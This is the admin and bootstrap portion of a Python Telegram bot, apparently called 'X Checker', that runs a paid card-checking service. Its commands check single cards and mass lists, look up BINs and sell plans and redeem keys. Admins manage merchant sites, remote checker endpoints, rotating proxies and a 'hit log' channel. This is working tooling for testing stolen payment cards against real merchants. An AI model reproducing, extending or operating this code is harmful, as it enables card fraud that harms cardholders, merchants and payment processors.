        r = c.execute("SELECT * FROM keys WHERE code=?", (code,)).fetchone()
        if not r: return await msg.answer(f"{pe('error1')} <b>Redeem · Failed</b>\n<blockquote>Key not found</blockquote>")
        if r["used"] >= r["max_uses"]:
            return await msg.answer(f"{pe('error1')} <b>Redeem · Failed</b>\n<blockquote>Key fully used</blockquote>")
        plan_key = resolve_plan(r["plan"]) or "free"
        days = max(0, int(r["days"] or 0))
        c.execute("UPDATE keys SET used=used+1 WHERE code=?", (code,))
        exp = (datetime.now(timezone.utc) + timedelta(days=days)).isoformat()
        c.execute("UPDATE users SET plan=?, expires_at=? WHERE uid=?", (plan_key, exp, uid))
    display_name = (get_plans().get(plan_key, {}).get("name") or plan_key)
    await msg.answer(
        f"{pe('check')} <b>Redeem · Success</b>\n{divider()}\n"
        f"{pe('crown')} <b>Plan</b> · {esc(display_name)}\n"
        f"{pe('clock')} <b>Days</b> · {days}\n{divider()}\n{pe('user')} {DEV_TAG}")

# ══════════════════════════════════════════════════════════════════════════════
#  ADMIN COMMANDS
# ══════════════════════════════════════════════════════════════════════════════
@router.message(Command("admin"))
async def cmd_admin(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    _pending_state.pop(uid, None)
    await msg.answer(admin_text(), reply_markup=admin_kb())

@router.message(Command("setbrand"))
async def cmd_setbrand(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    b = get_branding()
    arg = (msg.text or "").split(maxsplit=2)
    if len(arg) < 3:
        return await msg.answer(
            f"{pe('star')} <b>Branding</b>\n{divider()}\n"
            f"{pe('box')} <b>Bot Name</b> · <code>{esc(b['bot_name'])}</code>\n"
            f"{pe('user')} <b>Dev Name</b> · <code>{esc(b['dev_name'])}</code>\n"
            f"{pe('tag')} <b>Dev Username</b> · <code>@{esc(b['dev_user'])}</code>\n{divider()}\n"
            f"<b>Usage:</b>\n"
            f"<code>/setbrand bot_name &lt;text&gt;</code>\n"
            f"<code>/setbrand dev_name &lt;text&gt;</code>\n"
            f"<code>/setbrand dev_username &lt;username&gt;</code>")
    key = arg[1].strip().lower()
    val = arg[2].strip()[:64]
    if key not in ("bot_name", "dev_name", "dev_username"):
        return await msg.answer(f"{pe('error1')} Use: bot_name / dev_name / dev_username")
    if key == "dev_username":
        val = val.lstrip("@")
    set_setting(key, val)
    _rebrand()
    await msg.answer(f"{pe('check')} <b>Branding updated</b>\n<code>{esc(key)}</code> = <code>{esc(val)}</code>")

@router.message(Command("done_restore"))
async def cmd_done_restore(msg: Message):
    uid = msg.from_user.id
    if not is_admin(uid): return
    buf = _restore_buffers.get(uid)
    if not buf or not buf["parts"]:
        return await msg.answer(f"{pe('error1')} <b>No backup parts received</b>")
    parts = [buf["parts"][k] for k in sorted(buf["parts"].keys())]
    await _apply_restore(msg, uid, b"".join(parts), "multi-part")

@router.message(Command("testapi"))
async def cmd_testapi(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    test_card = normalize_cc(get_setting("test_card", DEFAULT_TEST_CARD)) or DEFAULT_TEST_CARD
    site = pick_site(uid) or ""
    proxies = get_live_proxies(uid)
    proxy = random.choice(proxies) if proxies else ""
    endpoint = pick_endpoint()
    params = {"cc": test_card, "site": site, "proxy": proxy}
    url = endpoint + "?" + urllib.parse.urlencode(params, safe="|")
    m = await msg.answer(f"{pe('loading')} <b>Testing API…</b>\n<code>{esc(url[:200])}</code>")
    try:
        async with http().get(url) as r:
            text = await r.text(errors="ignore")
            http_status = r.status
    except Exception as e:
        return await m.edit_text(f"{pe('error1')} <b>Request failed</b>\n<code>{esc(str(e)[:300])}</code>")
    out = (
        f"{pe('globe')} <b>API Test</b>\n{divider()}\n"
        f"{pe('bolt')} <b>Endpoint</b> · <code>{esc(endpoint)}</code>\n"
        f"{pe('globe')} <b>Site</b> · <code>{esc(site or 'NONE')}</code>\n"
        f"{pe('card')} <b>Test Card</b> · <code>{esc(test_card)}</code>\n"
        f"{pe('check')} <b>HTTP</b> · <code>{http_status}</code>\n{divider()}\n"
        f"<b>Raw Response:</b>\n<code>{esc(text[:1500])}</code>\n{divider()}\n"
        f"{pe('user')} {DEV_TAG}")
    await m.edit_text(out[:4000])

@router.message(Command("addsite"))
async def cmd_addsite(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        _pending_state[uid] = {"type": "addsite"}
        return await msg.answer(f"{pe('globe')} <b>Add Site(s)</b>\n{divider()}\nSend one per line / .txt.\nUse /cancel to abort.")
    await _bulk_add_sites(msg, arg[1], uid)

@router.message(Command("sites"))
async def cmd_sites(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    rows = get_sites_all()
    if not rows: return await msg.answer(f"{pe('error1')} No sites configured")
    lines = [f"{pe('globe')} <b>Sites ({len(rows)})</b>\n{divider()}"]
    for r in rows[:50]:
        st = r["status"]
        review = " ⚠️" if r.get("needs_review") else ""
        icon = "🟢" if st == "live" else ("🔴" if st == "dead" else "⚪")
        price = r["price"] or 0
        price_str = f"{price:.2f} {r['currency']}" if price > 0 else "—"
        lines.append(f"{icon}{review} <code>{esc(r['url'])}</code> · <b>{price_str}</b>")
    if len(rows) > 50: lines.append(f"<i>... and {len(rows)-50} more</i>")
    lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")
    await msg.answer("\n".join(lines)[:4000])

@router.message(Command("reviewsites"))
async def cmd_reviewsites(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    with db() as c:
        rows = c.execute(
            "SELECT url, review_reason, review_token FROM sites WHERE needs_review=1 ORDER BY flagged_at DESC LIMIT 20"
        ).fetchall()
    if not rows:
        return await msg.answer(f"{pe('check')} <b>No sites pending review</b>")
    for r in rows:
        token = r["review_token"] or ""
        kb = InlineKeyboardMarkup(inline_keyboard=[[
            pbtn("✓ Keep", icon="check", color="success", callback_data=f"site_keep:{token}"),
            pbtn("✗ Delete", icon="cross", color="danger", callback_data=f"site_del:{token}"),
        ]])
        await msg.answer(
            f"{pe('warn')} <b>Pending Review</b>\n{divider()}\n"
            f"{pe('globe')} <code>{esc(r['url'])}</code>\n"
            f"{pe('error1')} {esc(str(r['review_reason'])[:200])}",
            reply_markup=kb)

@router.message(Command("delsite"))
async def cmd_delsite(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        _pending_state[uid] = {"type": "delsite"}
        return await msg.answer(f"{pe('cross')} <b>Remove Site(s)</b>\nSend one per line / .txt.\nUse /cancel to abort.")
    await _bulk_del_sites(msg, arg[1], uid)

@router.message(Command("checksites"))
async def cmd_checksites(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    rows = get_sites_all()
    if not rows: return await msg.answer(f"{pe('error1')} No sites configured")

    test_card = normalize_cc(get_setting("test_card", DEFAULT_TEST_CARD))
    if not test_card:
        return await msg.answer(f"{pe('error1')} <b>Invalid test card in settings</b>\nUse /setsitecard")
    test_proxy = get_setting("test_proxy", "")
    if not test_proxy:
        owner_proxies = get_live_proxies(OWNER_ID)
        if owner_proxies: test_proxy = random.choice(owner_proxies)

    total = len(rows)
    m = await msg.answer(
        f"{pe('loading')} <b>Strict Site Check · 0/{total}</b>\n"
        f"<blockquote>Test card: <code>{esc(test_card)}</code>\n"
        f"Proxy: <code>{esc(test_proxy or 'none')}</code></blockquote>")

    results: List[Dict[str, Any]] = []
    done = 0
    last_edit = 0.0
    sem = asyncio.Semaphore(SITE_CHECK_CONC)

    async def one(row):
        nonlocal done, last_edit
        site_url = row["url"]
        async with sem:
            v = await validate_site_strict(site_url, test_card, test_proxy)
        if v["valid"]:
            update_site_check(site_url, "live", v["price"], v["currency"])
            results.append({"url": site_url, "status": "live", "removed": False,
                            "price": v["price"], "currency": v["currency"],
                            "reason": v["reason"]})
        else:
            del_site(site_url)
            results.append({"url": site_url, "status": "dead", "removed": True,
                            "price": 0.0, "currency": "USD", "reason": v["reason"]})
        done += 1
        now = time.time()
        if now - last_edit >= 2.0 and done < total:
            last_edit = now
            try:
                await m.edit_text(
                    f"{pe('loading')} <b>Strict Site Check · {done}/{total}</b>\n"
                    f"<code>{_bar(done * 100 / total)}</code>")
            except TelegramBadRequest: pass

    await asyncio.gather(*(one(r) for r in rows))

    live_cnt = sum(1 for r in results if r["status"] == "live")
    dead_cnt = sum(1 for r in results if r["status"] == "dead")

    def sort_key(r):
        order = {"live": 0, "dead": 1}
        return (order.get(r["status"], 2), -r.get("price", 0))
    results.sort(key=sort_key)

    lines = [
        f"{pe('check')} <b>Strict Site Check Complete</b>\n{divider()}",
        f"🟢 Live: <b>{live_cnt}</b> · 🔴 Removed: <b>{dead_cnt}</b>",
        divider(),
    ]
    for r in results[:30]:
        if r["status"] == "live":
            icon = "🟢"
            price_str = f"{r['price']:.2f} {r['currency']}" if r["price"] > 0 else "—"
            lines.append(f"{icon} <code>{esc(r['url'])}</code> · <b>{price_str}</b>")
        else:
            icon = "🔴"
            lines.append(f"{icon} <code>{esc(r['url'])}</code> · <i>{esc(r.get('reason',''))[:40]}</i>")
    if len(results) > 30: lines.append(f"<i>... and {len(results)-30} more</i>")
    lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")

    out = "\n".join(lines)[:4000]
    try: await m.edit_text(out)
    except: await msg.answer(out)

@router.message(Command("setsitecard"))
async def cmd_setsitecard(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        cur = get_setting("test_card", DEFAULT_TEST_CARD)
        return await msg.answer(
            f"{pe('card')} <b>Test Card</b>\nCurrent: <code>{esc(cur)}</code>\n"
            f"Usage: <code>/setsitecard 4111111111111111|12|30|123</code>")
    cc = normalize_cc(arg[1].strip())
    if not cc: return await msg.answer(f"{pe('error1')} Invalid card format")
    set_setting("test_card", cc)
    await msg.answer(f"{pe('check')} <b>Test card set</b>\n<code>{esc(cc)}</code>")

@router.message(Command("setsiteproxy"))
async def cmd_setsiteproxy(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        cur = get_setting("test_proxy", "")
        return await msg.answer(
            f"{pe('globe')} <b>Test Proxy</b>\nCurrent: <code>{esc(cur or 'none')}</code>\n"
            f"Usage: <code>/setsiteproxy host:port:user:pass</code>\nSend <code>-</code> to clear.")
    raw = arg[1].strip()
    if raw == "-":
        set_setting("test_proxy", "")
        return await msg.answer(f"{pe('check')} Test proxy cleared")
    p = norm_proxy(raw)
    if not p: return await msg.answer(f"{pe('error1')} Invalid proxy")
    set_setting("test_proxy", p)
    await msg.answer(f"{pe('check')} <b>Test proxy set</b>\n<code>{esc(p)}</code>")

@router.message(Command("addendpoint"))
async def cmd_addendpoint(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        _pending_state[uid] = {"type": "endpoint_add"}
        return await msg.answer(
            f"{pe('globe')} <b>Add Endpoint(s)</b>\n{divider()}\n"
            f"Send one per line / .txt.\nExample: <code>http://103.83.87.12:8081/</code>\nUse /cancel to abort.")
    await _bulk_add_endpoints(msg, arg[1], uid)

@router.message(Command("delendpoint"))
async def cmd_delendpoint(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        _pending_state[uid] = {"type": "endpoint_del"}
        return await msg.answer(f"{pe('cross')} <b>Remove Endpoint(s)</b>\nSend one per line / .txt.\nUse /cancel to abort.")
    await _bulk_del_endpoints(msg, arg[1], uid)

@router.message(Command("endpoints"))
async def cmd_endpoints(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    rows = get_endpoints_all()
    if not rows: return await msg.answer(f"{pe('error1')} No endpoints configured")
    lines = [f"{pe('globe')} <b>Endpoints ({len(rows)})</b>\n{divider()}"]
    for r in rows[:30]:
        st = "🟢" if r["enabled"] else "🔴"
        lines.append(f"{st} <code>{esc(r['url'])}</code>")
    if len(rows) > 30: lines.append(f"<i>... and {len(rows)-30} more</i>")
    lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")
    await msg.answer("\n".join(lines)[:4000])

@router.message(Command("channels"))
async def cmd_channels(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    await msg.answer(f"{pe('send')} <b>Channels &amp; Force Join</b>\n{divider()}", reply_markup=channels_kb())

@router.message(Command("giveplan"))
async def cmd_giveplan(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split()
    if len(arg) < 4: return await msg.answer("Usage: <code>/giveplan &lt;uid&gt; &lt;plan&gt; &lt;days&gt;</code>")
    try: u, plan_raw, days = int(arg[1]), arg[2].lower(), int(arg[3])
    except ValueError: return await msg.answer("Invalid args")
    if days <= 0: return await msg.answer(f"{pe('error1')} Days must be > 0")
    plan_key = resolve_plan(plan_raw)
    if not plan_key:
        return await msg.answer(f"{pe('error1')} Unknown plan: {esc(plan_raw)}\nValid: free, prem, max, unl")
    exp = (datetime.now(timezone.utc) + timedelta(days=days)).isoformat()
    with db() as c: c.execute("UPDATE users SET plan=?, expires_at=? WHERE uid=?", (plan_key, exp, u))
    await msg.answer(f"{pe('check')} <b>Gave {esc(plan_key)} ({days}d) to</b> <code>{u}</code>")

@router.message(Command("givecredit"))
async def cmd_givecredit(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split()
    if len(arg) < 3: return await msg.answer("Usage: <code>/givecredit &lt;uid&gt; &lt;amt&gt;</code>")
    try: u, amt = int(arg[1]), int(arg[2])
    except ValueError: return await msg.answer("Invalid args")
    if amt <= 0: return await msg.answer(f"{pe('error1')} Amount must be > 0")
    with db() as c: c.execute("UPDATE users SET credits=credits+? WHERE uid=?", (amt, u))
    await msg.answer(f"{pe('gem')} <b>+{amt} credits to</b> <code>{u}</code>")

@router.message(Command("ban"))
async def cmd_ban(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=2)
    if len(arg) < 2: return await msg.answer("Usage: <code>/ban &lt;uid&gt; [reason]</code>")
    try: u = int(arg[1])
    except ValueError: return await msg.answer("Invalid uid")
    reason = arg[2] if len(arg) > 2 else "No reason"
    with db() as c: c.execute("UPDATE users SET banned=1, ban_reason=? WHERE uid=?", (reason, u))
    await msg.answer(f"{pe('ban')} <b>Banned</b> <code>{u}</code>")

@router.message(Command("unban"))
async def cmd_unban(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2: return await msg.answer("Usage: <code>/unban &lt;uid&gt;</code>")
    try: u = int(arg[1])
    except ValueError: return await msg.answer("Invalid uid")
    with db() as c: c.execute("UPDATE users SET banned=0, ban_reason='' WHERE uid=?", (u,))
    await msg.answer(f"{pe('check')} <b>Unbanned</b> <code>{u}</code>")

@router.message(Command("broadcast"))
async def cmd_broadcast(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2: return await msg.answer("Usage: <code>/broadcast &lt;text&gt;</code>")
    with db() as c: uids = [r["uid"] for r in c.execute("SELECT uid FROM users").fetchall()]
    ok = 0
    for u in uids:
        try: await bot.send_message(u, arg[1]); ok += 1
        except: pass
        await asyncio.sleep(BROADCAST_DELAY)
    await msg.answer(f"{pe('send')} <b>Sent to</b> {ok}/{len(uids)}")

@router.message(Command("keygen"))
async def cmd_keygen(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split()
    if len(arg) < 4: return await msg.answer("Usage: <code>/keygen &lt;plan&gt; &lt;days&gt; &lt;uses&gt;</code>")
    try: plan_raw, days, maxu = arg[1].lower(), int(arg[2]), int(arg[3])
    except ValueError: return await msg.answer("Invalid args")
    if days <= 0 or maxu <= 0: return await msg.answer(f"{pe('error1')} Days and uses must be > 0")
    plan_key = resolve_plan(plan_raw)
    if not plan_key:
        return await msg.answer(f"{pe('error1')} Unknown plan: {esc(plan_raw)}")
    code = (f"X-{''.join(random.choices(string.ascii_uppercase + string.digits, k=4))}"
            f"-{''.join(random.choices(string.ascii_uppercase + string.digits, k=4))}"
            f"-{''.join(random.choices(string.ascii_uppercase + string.digits, k=4))}")
    with db() as c:
        c.execute("INSERT INTO keys(code,plan,days,max_uses,created_at) VALUES (?,?,?,?,?)",
                  (code, plan_key, days, maxu, datetime.now(timezone.utc).isoformat()))
    await msg.answer(
        f"{pe('key')} <b>Key Generated</b>\n{divider()}\n"
        f"{pe('box')} <b>Key</b> · <code>{code}</code>\n"
        f"{pe('crown')} <b>Plan</b> · {esc(plan_key)}\n"
        f"{pe('clock')} <b>Days</b> · {days}\n"
        f"{pe('bolt')} <b>Max Uses</b> · {maxu}\n{divider()}\n{pe('plus')} /redeem {code}")

@router.message(Command("maintenance"))
async def cmd_maint(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    val = "1" if len(arg) > 1 and arg[1].strip().lower() in ("on", "1", "true") else "0"
    set_setting("maintenance", val)
    await msg.answer(f"{pe('warn')} <b>Maintenance {'ON' if val == '1' else 'OFF'}</b>")

@router.message(Command("lock"))
async def cmd_lock(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_owner(uid): return await msg.answer(f"{pe('error1')} Owner only")
    set_setting("bot_locked", "1")
    await msg.answer(f"{pe('lock')} <b>Bot Locked</b>")

@router.message(Command("unlock"))
async def cmd_unlock(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_owner(uid): return await msg.answer(f"{pe('error1')} Owner only")
    set_setting("bot_locked", "0")
    await msg.answer(f"{pe('unlock')} <b>Bot Unlocked</b>")

@router.message(Command("addadmin"))
async def cmd_addadmin(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_owner(uid): return await msg.answer(f"{pe('error1')} Owner only")
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2: return await msg.answer("Usage: <code>/addadmin &lt;uid1&gt; [uid2 ...]</code>")
    uids = re.findall(r"\d+", arg[1])
    if not uids: return await msg.answer("No valid UIDs found")
    added = 0
    for u in uids:
        with db() as c:
            n = c.execute("INSERT OR IGNORE INTO admins(uid,added_by,ts) VALUES (?,?,?)",
                          (int(u), uid, datetime.now(timezone.utc).isoformat())).rowcount
        if n > 0: added += 1
    await msg.answer(f"{pe('check')} <b>Admins added</b> · {added}")

@router.message(Command("addowner"))
async def cmd_addowner(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_owner(uid): return await msg.answer(f"{pe('error1')} Owner only")
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2: return await msg.answer("Usage: <code>/addowner &lt;uid1&gt; [uid2 ...]</code>")
    uids = re.findall(r"\d+", arg[1])
    if not uids: return await msg.answer("No valid UIDs found")
    added = 0
    for u in uids:
        with db() as c:
            n = c.execute("INSERT OR IGNORE INTO owners(uid,added_by,ts) VALUES (?,?,?)",
                          (int(u), uid, datetime.now(timezone.utc).isoformat())).rowcount
        if n > 0: added += 1
    await msg.answer(f"{pe('check')} <b>Owners added</b> · {added}")

@router.message(Command("totalusers"))
async def cmd_totalusers(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    with db() as c:
        total = c.execute("SELECT COUNT(*) AS n FROM users").fetchone()["n"]
        banned = c.execute("SELECT COUNT(*) AS n FROM users WHERE banned=1").fetchone()["n"]
        paid = c.execute("SELECT COUNT(*) AS n FROM users WHERE plan != 'free'").fetchone()["n"]
    await msg.answer(
        f"{pe('box')} <b>Total Users</b>\n{divider()}\n"
        f"{pe('user')} <b>Total</b> · {total}\n"
        f"{pe('ban')} <b>Banned</b> · {banned}\n"
        f"{pe('crown')} <b>Paid</b> · {paid}\n"
        f"{pe('approve2')} <b>Free</b> · {total - paid}\n{divider()}\n{pe('user')} {DEV_TAG}")

@router.message(Command("logs"))
async def cmd_logs(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    with db() as c:
        rows = c.execute("SELECT cc, response FROM logs ORDER BY id DESC LIMIT 20").fetchall()
    if not rows: return await msg.answer(f"{pe('error1')} No logs")
    lines = [f"{pe('box')} <b>Logs</b>\n{divider()}"]
    for r in rows:
        lines.append(f"{pe('cross')} <code>{esc(r['cc'][-4:])} · {esc(str(r['response'])[:60])}</code>")
    lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")
    await msg.answer("\n".join(lines))

# ══════════════════════════════════════════════════════════════════════════════
#  ADMIN CALLBACKS — BACKUP / RESTORE / BRANDING
# ══════════════════════════════════════════════════════════════════════════════
@router.callback_query(F.data == "adm:backup")
async def cb_backup(q: CallbackQuery):
    if not is_admin(q.from_user.id): return await q.answer("Admin only", show_alert=True)
    await q.answer("Creating backup...")
    await _send_backup_to(q.message.chat.id)
    await q.message.answer(f"{pe('check')} <b>Backup sent</b>")

@router.callback_query(F.data == "adm:restore")
async def cb_restore(q: CallbackQuery):
    uid = q.from_user.id
    if not is_admin(uid): return await q.answer("Admin only", show_alert=True)
    _pending_state[uid] = {"type": "restore"}
    _restore_buffers.pop(uid, None)
    await q.answer()
    await q.message.answer(
        f"{pe('plus')} <b>Restore Database</b>\n{divider()}\n"
        f"Upload the backup file (<code>.db.gz</code>).\n"
        f"Multi-part: upload all parts, then send <code>/done_restore</code>.\n"
        f"<b>⚠️ This REPLACES the current database!</b>\n"
        f"Use /cancel to abort.")

@router.callback_query(F.data == "adm:branding")
async def cb_branding(q: CallbackQuery):
    if not is_admin(q.from_user.id): return await q.answer("Admin only", show_alert=True)
    await q.answer()
    b = get_branding()
    await q.message.answer(
        f"{pe('star')} <b>Branding</b>\n{divider()}\n"
        f"{pe('box')} <b>Bot Name</b> · <code>{esc(b['bot_name'])}</code>\n"
        f"{pe('user')} <b>Dev Name</b> · <code>{esc(b['dev_name'])}</code>\n"
        f"{pe('tag')} <b>Dev Username</b> · <code>@{esc(b['dev_user'])}</code>\n{divider()}\n"
        f"Change via:\n"
        f"<code>/setbrand bot_name &lt;text&gt;</code>\n"
        f"<code>/setbrand dev_name &lt;text&gt;</code>\n"
        f"<code>/setbrand dev_username &lt;username&gt;</code>")

# ══════════════════════════════════════════════════════════════════════════════
#  ADMIN INPUT PROCESSOR
# ══════════════════════════════════════════════════════════════════════════════
async def _add_force_channel(chat_ref: str):
    try:
        chat = await bot.get_chat(chat_ref)
        chat_id = str(chat.id)
        title = chat.title or str(chat_id)
        invite_link = ""
        if chat.username: invite_link = f"https://t.me/{chat.username}"
        elif chat.invite_link: invite_link = chat.invite_link
        if not invite_link:
            try:
                link = await bot.create_chat_invite_link(chat.id)
                invite_link = link.invite_link
            except: pass
        with db() as c:
            c.execute(
                "INSERT INTO force_channels(chat_id, title, invite_link, enabled) VALUES (?,?,?,1) "
                "ON CONFLICT(chat_id) DO UPDATE SET title=excluded.title, invite_link=excluded.invite_link, enabled=1",
                (chat_id, title, invite_link))
        return True, f"{title} ({chat_id})"
    except Exception as e:
        return False, str(e)

async def _process_admin_input(msg: Message, uid: int, state: dict, text: str):
    t = state.get("type")
    if t == "setproxy":
        return await _bulk_add_proxies(msg, text, uid)
    if not is_admin(uid):
        return await msg.answer(f"{pe('error1')} Admin only")

    if t == "addsite":
        await _bulk_add_sites(msg, text, uid)
    elif t == "delsite":
        await _bulk_del_sites(msg, text, uid)
    elif t == "endpoint_add":
        await _bulk_add_endpoints(msg, text, uid)
    elif t == "endpoint_del":
        await _bulk_del_endpoints(msg, text, uid)
    elif t == "fj_add":
        ok, info = await _add_force_channel(text.strip())
        if ok:
            await msg.answer(f"{pe('check')} <b>Force Join Added</b>\n<code>{esc(info)}</code>")
        else:
            await msg.answer(f"{pe('error1')} <b>Failed</b>\n<code>{esc(info)[:200]}</code>")
    elif t == "fj_del":
        with db() as c:
            c.execute("DELETE FROM force_channels WHERE chat_id=?", (text.strip(),))
        await msg.answer(f"{pe('cross')} <b>Force Join removed</b>")
    elif t == "hit":
        set_setting("hit_log_channel", text.strip())
        await msg.answer(f"{pe('check')} Hit log channel set")
    elif t == "fb":
        set_setting("feedback_group", text.strip())
        await msg.answer(f"{pe('check')} Feedback group set")
    elif t == "notify":
        set_setting("notify_channel", text.strip())
        await msg.answer(f"{pe('check')} Notify channel set")
    elif t == "worker":
        set_setting("worker_url", text.strip())
        await msg.answer(f"{pe('check')} Worker URL set")
    elif t == "workerkey":
        set_setting("worker_key", text.strip())
        await msg.answer(f"{pe('check')} Worker key set")
    elif t == "testcard":
        cc = normalize_cc(text.strip())
        if not cc: await msg.answer(f"{pe('error1')} Invalid card")
        else:
            set_setting("test_card", cc)
            await msg.answer(f"{pe('check')} Test card set")
    elif t == "testproxy":
        p = norm_proxy(text.strip())
        if not p: await msg.answer(f"{pe('error1')} Invalid proxy")
        else:
            set_setting("test_proxy", p)
            await msg.answer(f"{pe('check')} Test proxy set")
    else:
        await msg.answer(f"{pe('error1')} Unknown action")

@router.message(F.text & ~F.text.startswith("/"))
async def _on_pending_text(msg: Message):
    uid = msg.from_user.id
    state = _pending_state.get(uid)
    if not state:
        return
    _pending_state.pop(uid, None)
    await _process_admin_input(msg, uid, state, msg.text or "")

# ══════════════════════════════════════════════════════════════════════════════
#  BOOTSTRAP
# ══════════════════════════════════════════════════════════════════════════════
async def main():
    init_db()
    _rebrand()
    try:
        await bot.set_my_commands([
            BotCommand(command="start",    description="Start"),
            BotCommand(command="sh",       description="Check single card"),
            BotCommand(command="msh",      description="Mass check"),
            BotCommand(command="bin",      description="BIN lookup"),
            BotCommand(command="plans",    description="Plans"),
            BotCommand(command="profile",  description="Profile"),
            BotCommand(command="buy",      description="Buy plan"),
            BotCommand(command="proxy",    description="Add proxy"),
            BotCommand(command="redeem",   description="Redeem key"),
            BotCommand(command="feedback", description="Send feedback"),
            BotCommand(command="cancel",   description="Cancel"),
        ])
    except Exception as e:
        log.warning(f"set_my_commands: {e}")
    asyncio.create_task(_autodelete_loop())
    asyncio.create_task(_daily_backup_loop())
    log.info("X Checker starting...")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
